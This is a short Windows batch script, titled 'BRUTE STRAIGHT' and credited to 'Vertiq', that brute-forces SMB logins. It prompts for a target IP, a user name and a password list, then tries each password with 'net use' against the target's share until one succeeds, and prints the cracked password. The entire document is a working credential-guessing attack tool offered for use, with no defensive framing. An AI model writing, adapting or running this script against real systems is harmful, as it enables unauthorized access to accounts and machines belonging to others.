@echo off
title BRUTE STRAIGHT - by Vertiq
set /p ip="Enter IP Address: "
set /p user="Enter user: "
set /p wordlist="Enter Password list: "

for /f %%a in (%wordlist%) do (
  set pass=%%a
  call :attempt 
)
echo Password mot Found :(
pause
exit

:success
echo Password Found!: %pass%
net use \\%ip% /d /y >nul 2>&1
pause
exit

:attempt
net use \\%ip% /user:%user% %pass% >nul 2>&1
echo attempt %pass%
if %errorlevel% EQU 0 goto success
